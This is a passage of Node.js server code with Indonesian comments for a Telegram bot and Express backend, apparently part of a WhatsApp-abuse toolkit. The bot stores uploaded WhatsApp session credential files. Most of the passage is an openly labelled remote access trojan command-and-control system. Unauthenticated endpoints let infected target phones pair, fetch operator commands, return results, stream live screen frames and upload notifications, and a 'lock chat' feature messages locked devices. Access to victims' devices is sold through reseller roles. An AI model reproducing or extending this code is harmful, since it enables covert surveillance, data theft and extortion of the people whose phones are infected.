    return done(`<h3>✅ Akun ${esc(role)} dibuat</h3><p>👤 <code>${esc(username)}</code><br>🔐 <code>${esc(password)}</code></p>` +
      `<p><tg-button type="copy_text" text="${esc(`${username}|${password}`.slice(0, 256))}">📋 Salin akun</tg-button></p>`);
  }

  if (!user) return fail('User tidak ditemukan.');

  if (action === 'find_user') {
    return done(`<h3>👤 ${esc(user.username)}</h3><p>Role: ${esc(user.role)}<br>Expired: ${esc(user.expiredDate)} ${isExpired(user) ? '🔴' : '🟢'}</p>`);
  }
  if (action === 'set_expire') {
    const days = Number(p[1]);
    if (!Number.isInteger(days) || days < 1) return fail('Jumlah hari tidak valid.');
    if (!isOwner && user.role !== 'member') return fail("Kamu hanya bisa memperpanjang role 'member'.");
    // Akun yang sudah mati dihitung dari hari ini
    user.expiredDate = addDays(isExpired(user) ? new Date() : user.expiredDate, days);
    saveDatabase(db);
    return done(`<p>✅ <b>${esc(username)}</b> aktif sampai ${user.expiredDate}</p>`);
  }
  if (action === 'delete_user' && isOwner) {
    saveDatabase(db.filter(u => u !== user));
    return done(`<p>🗑️ User <b>${esc(username)}</b> dihapus.</p>`);
  }
}

bot.on('message', async msg => {
  const chatId = msg.chat.id;
  const id = msg.from.id;
  if (!access(id).isUser) return; // dulu siapa pun bisa upload file

  if (msg.text) {
    const wait = pending.get(id);
    if (!wait || msg.chat.type !== 'private') return;
    pending.delete(id);
    if (/^\/?(start|menu|clear|restart)\b/.test(msg.text)) return;
    del(chatId, wait.msgId); // hapus pesan format
    return handleInput(id, wait.action, msg.text);
  }

  const fileName = path.basename(msg.document?.file_name || '');
  if (!fileName.endsWith('.json')) return;
  try {
    const file = await bot.getFile(msg.document.file_id);
    const buffer = await downloadToBuffer(`https://api.telegram.org/file/bot${TOKEN}/${file.file_path}`);
    const json = JSON.parse(buffer.toString());
    if (!isValidBaileysCreds(json)) return sendRich(chatId, '<p>❌ Bukan <code>creds.json</code> Baileys yang valid.</p>');

    const folder = path.join(__dirname, 'permenmd');
    fs.mkdirSync(folder, { recursive: true });
    let name = fileName;
    if (fs.existsSync(path.join(folder, name))) name = `${path.basename(name, '.json')}-${Date.now()}.json`;
    fs.writeFileSync(path.join(folder, name), JSON.stringify(json));
    sendRich(chatId, `<p>✅ Disimpan sebagai <code>${esc(name)}</code></p>` + back);
  } catch (err) {
    console.error(err);
    sendRich(chatId, '<p>⚠️ Gagal memproses file.</p>');
  }
});

bot.onText(/^\/?clear\b/, msg => {
  const chatId = msg.chat.id;
  if (!access(msg.from.id).isOwner) return sendRich(chatId, '<h3>❌ Akses ditolak</h3>');
  try {
    if (!fs.existsSync(SESSION_PATH)) return sendRich(chatId, '<p>⚠️ Folder sesi tidak ditemukan.</p>');
    let count = 0;
    for (const name of fs.readdirSync(SESSION_PATH)) {
      const dir = path.join(SESSION_PATH, name);
      if (!fs.lstatSync(dir).isDirectory()) continue;
      if (!fs.readdirSync(dir).some(f => f.endsWith('.json'))) {
        fs.rmSync(dir, { recursive: true, force: true });
        count++;
      }
    }
    sendRich(chatId, `<p>🧹 ${count} folder sesi kosong dihapus.</p>` + back);
  } catch (err) {
    console.error('[ERROR] Cleanup failed:', err);
    sendRich(chatId, '<p>⚠️ Pembersihan gagal.</p>');
  }
});

bot.onText(/^\/?restart\b/, async msg => {
  if (!access(msg.from.id).isOwner) return sendRich(msg.chat.id, '<h3>❌ Akses ditolak</h3>');
  await sendRich(msg.chat.id, '<p>⚙️ <b>Restarting...</b></p>');
  await unfollowAllChannel();
  setTimeout(() => process.exit(0), 2000); // perlu pm2/panel agar nyala lagi
});

setTimeout(() => sendTelegramNotif('✅ *Server Online*\nSystem Status: *RUNNING*'), 3000);

setInterval(async () => {
  try {
    const waktu = new Date().toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' });
    await sendTelegramNotif(`☀️ server nyala jink~\nSystem Status: *RUNNING*\nUptime: ${uptime()}\n🕐 Waktu: ${waktu}`);
  } catch (_) {}
}, 30 * 60 * 1000);



// ═══════════════════════════════════════════════════════════
// 🧹 AUTO CLEAN — bersihkan file menumpuk secara otomatis
// ═══════════════════════════════════════════════════════════



// ===== Start Express Server =====
server.listen(PORT, () => {
  console.log(`🚀 Server aktif di http://localhost:${PORT}`);
  startVipSessions();
  startUserSessions();

  console.log(`[✅ SERVER] Suraxx ready — semua fitur aktif.`);
});


// ════════════════════════════════════════════════════════════════════════════
// ██████████  RAT CONTROL SYSTEM  ██████████████████████████████████████████
// ════════════════════════════════════════════════════════════════════════════

const RAT_TARGETS = './rat_targets.json';
const RAT_LIVE    = {};
const RAT_ALLOWED = ['owner','high owner','high admin','admin','vip','reseller'];

function readRat(f) {
  try { return JSON.parse(fs.existsSync(f) ? fs.readFileSync(f,'utf8')||'[]' : '[]'); } catch { return []; }
}
function saveRat(f,d) { try { fs.writeFileSync(f, JSON.stringify(d,null,2)); } catch(_) {} }
function genPairId() { return crypto.randomBytes(8).toString('hex').toUpperCase(); }

// ── Role Guard: blok member ─────────────────────────────────────────────────
function ratGuard(req, res, next) {
  const key = req.query.key || req.body?.key;
  const user = getUserObjectByKey(key);
  if (!user) return res.json({ valid: false, message: 'Invalid key' });
  const role = (user.role || '').toLowerCase();
  if (!RAT_ALLOWED.includes(role)) return res.json({ valid: false, message: 'Akses ditolak. Fitur RAT hanya untuk Owner, Admin, VIP, dan Reseller.' });
  req._ratUser = user;
  next();
}

// ── Startup: generate pairId untuk semua user yang belum punya ──────────────
(function generateAllPairIds() {
  try {
    const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
    let changed = false;
    for (let i = 0; i < db.length; i++) {
      if (!db[i].pairId) { db[i].pairId = genPairId(); changed = true; console.log(`[RAT-STARTUP] pairId generated: ${db[i].username} → ${db[i].pairId}`); }
    }
    if (changed) fs.writeFileSync('./database.json', JSON.stringify(db,null,2));
    else console.log('[RAT-STARTUP] All users already have pairId');
  } catch(e) { console.error('[RAT-STARTUP] Error:', e.message); }
})();

// ── Device Permission Endpoints ─────────────────────────────────────────────
app.get('/devicePerms', ratGuard, (req, res) => {
  const { username } = req.query;
  const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '{}');
  const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
  const role = (req._ratUser.role||'').toLowerCase();
  const isHighRole = ['owner','high owner','high admin','admin','reseller','vip'].includes(role);
  // Jika yang dicek adalah diri sendiri dan role tinggi → auto approve
  if (isHighRole && (!username || username === req._ratUser.username)) {
    return res.json({ valid: true, approved: true, allDevices: true, devices: [] });
  }
  const ownerPerms = perms[req._ratUser.username] || {};
  const targetPerm = ownerPerms[username] || { approved: false, allDevices: false, devices: [] };
  res.json({ valid: true, ...targetPerm });
});

app.post('/setDevicePerm', ratGuard, (req, res) => {
  const { username, approved, allDevices, devices } = req.body;
  const role = (req._ratUser.role||'').toLowerCase();
  const canSetPerm = ['owner','high owner','high admin','admin','reseller','vip'].includes(role);
  if (!canSetPerm) return res.json({ valid: false, message: 'Role tidak diizinkan set permission' });
  const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
  if (!perms[req._ratUser.username]) perms[req._ratUser.username] = {};
  perms[req._ratUser.username][username] = { approved: !!approved, allDevices: !!allDevices, devices: devices||[] };
  fs.writeFileSync('./rat_perms.json', JSON.stringify(perms,null,2));
  res.json({ valid: true });
});

app.get('/listDevicePerms', ratGuard, (req, res) => {
  const role = (req._ratUser.role||'').toLowerCase();
  const canList = ['owner','high owner','high admin','admin','reseller','vip'].includes(role);
  if (!canList) return res.json({ valid: false, message: 'Role tidak diizinkan' });
  const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
  res.json({ valid: true, perms: perms[req._ratUser.username] || {} });
});

app.get('/api/device/getPerms',  ratGuard, (req, res) => { req.url = '/devicePerms?'   + (req.url.split('?')[1]||''); app.handle(req, res); });
app.post('/api/device/setPerm',  ratGuard, (req, res) => { req.url = '/setDevicePerm?' + (req.url.split('?')[1]||''); app.handle(req, res); });
app.get('/api/device/listPerms', ratGuard, (req, res) => { req.url = '/listDevicePerms?'+(req.url.split('?')[1]||''); app.handle(req, res); });

// ── RAT Core Endpoints ──────────────────────────────────────────────────────
app.get('/rat/pairid', ratGuard, (req, res) => {
  const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
  const idx = db.findIndex(u => u.username === req._ratUser.username);
  if (idx === -1) return res.json({ valid: false, message: 'User not found' });
  if (!db[idx].pairId) { db[idx].pairId = genPairId(); fs.writeFileSync('./database.json', JSON.stringify(db,null,2)); }
  res.json({ valid: true, pairId: db[idx].pairId });
});

app.post('/rat/grant-member', ratGuard, (req, res) => {
  const role = (req._ratUser.role||'').toLowerCase();
  const canGrant = ['owner','high owner','high admin','admin','reseller','vip'].includes(role);
  if (!canGrant) return res.json({ valid: false, message: 'Role tidak diizinkan grant akses' });
  const { memberUsername } = req.body;
  const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
  if (!perms[req._ratUser.username]) perms[req._ratUser.username] = {};
  perms[req._ratUser.username][memberUsername] = { approved: true, allDevices: true, devices: [] };
  fs.writeFileSync('./rat_perms.json', JSON.stringify(perms,null,2));
  res.json({ valid: true });
});

app.post('/rat/revoke-member', ratGuard, (req, res) => {
  const role = (req._ratUser.role||'').toLowerCase();
  const canRevoke = ['owner','high owner','high admin','admin','reseller','vip'].includes(role);
  if (!canRevoke) return res.json({ valid: false, message: 'Role tidak diizinkan revoke akses' });
  const { memberUsername } = req.body;
  const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
  if (perms[req._ratUser.username]) delete perms[req._ratUser.username][memberUsername];
  fs.writeFileSync('./rat_perms.json', JSON.stringify(perms,null,2));
  res.json({ valid: true });
});

app.get('/rat/my-devices', ratGuard, (req, res) => {
  const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
  const user = req._ratUser;
  const targets = readRat(RAT_TARGETS);
  const role = (user.role||'').toLowerCase();
  const isOwnerLevel = ['owner','high owner'].includes(role);
  const isAdminLevel = ['high admin','admin'].includes(role);
  const isResellerVip = ['reseller','vip'].includes(role);
  let devices;

  if (isOwnerLevel || isAdminLevel || isResellerVip) {
    // Semua role tinggi langsung pakai pairId sendiri → lihat device milik sendiri
    const dbUser = db.find(u => u.username === user.username);
    if (!dbUser) return res.json({ valid: true, devices: [] });
    // Auto-approve diri sendiri di rat_perms supaya APK tidak tampilkan "Akses belum disetujui"
    try {
      const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
      if (!perms[user.username]) perms[user.username] = {};
      if (!perms[user.username][user.username]) {
        perms[user.username][user.username] = { approved: true, allDevices: true, devices: [] };
        fs.writeFileSync('./rat_perms.json', JSON.stringify(perms,null,2));
      }
    } catch(_) {}
    devices = targets.filter(t => t.ownerPairId === dbUser.pairId);
  } else {
    // Member atau role lain → cek perms dari owner
    const perms = JSON.parse(fs.existsSync('./rat_perms.json') ? fs.readFileSync('./rat_perms.json','utf8')||'{}' : '{}');
    const ownerEntry = Object.entries(perms).find(([,p]) => p[user.username]?.approved);
    if (!ownerEntry) return res.json({ valid: true, devices: [] });
    const [ownerName, ownerPerms] = ownerEntry;
    const perm = ownerPerms[user.username];
    const ownerUser = db.find(u => u.username === ownerName);
    const ownerDevices = targets.filter(t => t.ownerPairId === ownerUser?.pairId);
    devices = perm.allDevices ? ownerDevices : ownerDevices.filter(d => perm.devices?.includes(d.id));
  }
  res.json({ valid: true, devices });
});

// ── Pair + Command + Response ────────────────────────────────────────────────
app.post('/api/pair-target', (req, res) => {
  // Endpoint ini dipanggil dari APK target (bukan dari user login), jadi pakai pairId bukan sessionKey
  const { pairId, deviceId, model, battery } = req.body;
  if (!pairId || !deviceId) return res.status(400).json({ error: 'Missing fields' });
  const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
  const owner = db.find(u => u.pairId === pairId);
  if (!owner) return res.status(403).json({ error: 'Invalid pairId' });
  let t = readRat(RAT_TARGETS);
  const idx = t.findIndex(d => d.id === deviceId);
  const entry = { id: deviceId, model: model||'Unknown', battery: battery||'?', ownerPairId: pairId, lastSeen: new Date().toISOString() };
  if (idx >= 0) t[idx] = { ...t[idx], ...entry }; else t.push(entry);
  saveRat(RAT_TARGETS, t);
  res.json({ valid: true, message: 'Paired' });
});

app.post('/api/send-command', ratGuard, (req, res) => {
  const { id, command, extra } = req.body;
  let cmds = readRat('./rat_commands.json');
  cmds = cmds.filter(c => c.id !== id);
  cmds.push({ id, command, extra: extra||'', ts: Date.now() });
  saveRat('./rat_commands.json', cmds);
  res.json({ valid: true });
});

app.get('/api/get-command/:id', (req, res) => {
  // Dipanggil dari APK target, no auth needed
  let cmds = readRat('./rat_commands.json');
  const cmd = cmds.find(c => c.id === req.params.id);
  if (!cmd) return res.json({});
  cmds = cmds.filter(c => c.id !== req.params.id);
  saveRat('./rat_commands.json', cmds);
  let t = readRat(RAT_TARGETS);
  const idx = t.findIndex(d => d.id === req.params.id);
  if (idx >= 0) { t[idx].lastSeen = new Date().toISOString(); saveRat(RAT_TARGETS, t); }
  res.json(cmd);
});

app.post('/api/post-response/:id', (req, res) => {
  // Dari APK target, no auth
  let resp = readRat('./rat_responses.json');
  resp = resp.filter(r => r.id !== req.params.id);
  resp.push({ id: req.params.id, cmd: req.body.cmd||'', data: req.body.data||{}, ts: Date.now() });
  saveRat('./rat_responses.json', resp);
  res.json({ valid: true });
});

app.get('/api/get-response/:id', ratGuard, (req, res) => {
  const resp = readRat('./rat_responses.json');
  const r = resp.find(r => r.id === req.params.id);
  res.json(r || {});
});

// ── Live Frame ───────────────────────────────────────────────────────────────
app.post('/api/live-frame/:id', (req, res) => {
  // Dari APK target, no auth
  const { frame, ts } = req.body;
  RAT_LIVE[req.params.id] = { frame, ts: ts || Date.now() };
  res.json({ valid: true });
});

app.get('/api/live-frame/:id', ratGuard, (req, res) => {
  const d = RAT_LIVE[req.params.id];
  if (!d || Date.now() - d.ts > 5000) return res.json({ frame: '' });
  res.json({ frame: d.frame });
});

// ── Notifications ────────────────────────────────────────────────────────────
app.post('/api/post-notification/:id', (req, res) => {
  // Dari APK target, no auth
  let notifs = readRat('./rat_notifs.json');
  notifs.push({ id: req.params.id, ...req.body, ts: Date.now() });
  if (notifs.length > 200) notifs = notifs.slice(-200);
  saveRat('./rat_notifs.json', notifs);
  res.json({ valid: true });
});

app.get('/api/get-notifications/:id', ratGuard, (req, res) => {
  const notifs = readRat('./rat_notifs.json');
  res.json(notifs.filter(n => n.id === req.params.id).slice(-50));
});

// ── Lock Chat ────────────────────────────────────────────────────────────────
app.post('/api/lock-chat/:id', ratGuard, (req, res) => {
  let chats = readRat('./rat_chats.json');
  if (!Array.isArray(chats)) chats = [];
  chats.push({ id: req.params.id, from: req.body.from||'owner', text: req.body.text||'', time: new Date().toLocaleTimeString('id-ID') });
  if (chats.length > 500) chats = chats.slice(-500);
  saveRat('./rat_chats.json', chats);
  res.json({ valid: true });
});

app.get('/api/lock-chat/:id', (req, res) => {
  // Dari APK target boleh baca chat
  const chats = readRat('./rat_chats.json');
  const last = chats.filter(c => c.id === req.params.id).slice(-1)[0];
  res.json(last || {});
});

app.get('/api/lock-chat-all/:id', ratGuard, (req, res) => {
  const chats = readRat('./rat_chats.json');
  res.json({ messages: chats.filter(c => c.id === req.params.id).slice(-100) });
});

app.delete('/api/lock-chat/:id', ratGuard, (req, res) => {
  let chats = readRat('./rat_chats.json');
  chats = chats.filter(c => c.id !== req.params.id);
  saveRat('./rat_chats.json', chats);
  res.json({ valid: true });
});

// ── Auto cleanup setiap jam ───────────────────────────────────────────────────
['rat_targets','rat_commands','rat_responses','rat_notifs'].forEach(f => {
  setInterval(() => {
    try {
      let data = readRat(`./${f}.json`);
      const now = Date.now();
      if (f === 'rat_commands')  data = data.filter(d => now - (d.ts||0) < 60000);
      if (f === 'rat_responses') data = data.filter(d => now - (d.ts||0) < 120000);
      saveRat(`./${f}.json`, data);
    } catch(_) {}
  }, 3600000);
});

// ── Admin RAT endpoints ──────────────────────────────────────────────────────
app.get('/admin/listpairids', ratGuard, (req, res) => {
  const role = (req._ratUser.role||'').toLowerCase();
  if (!['owner','high owner','high admin','admin'].includes(role)) return res.json({ valid: false, message: 'Minimal role Admin' });
  const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
  res.json({ valid: true, users: db.map(u => ({ username: u.username, pairId: u.pairId||null })) });
});

app.get('/admin/genpairid', ratGuard, (req, res) => {
  const role = (req._ratUser.role||'').toLowerCase();
  if (!['owner','high owner','high admin','admin'].includes(role)) return res.json({ valid: false, message: 'Minimal role Admin' });
  const { username } = req.query;
  const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
  const idx = db.findIndex(u => u.username === username);
  if (idx === -1) return res.json({ valid: false, message: 'User not found' });
  db[idx].pairId = genPairId();
  fs.writeFileSync('./database.json', JSON.stringify(db,null,2));
  res.json({ valid: true, pairId: db[idx].pairId });
});

// ════════════════════════════════════════════════════════════════════════════
// ██████████  END RAT CONTROL SYSTEM  ████████████████████████████████████████
// ════════════════════════════════════════════════════════════════════════════
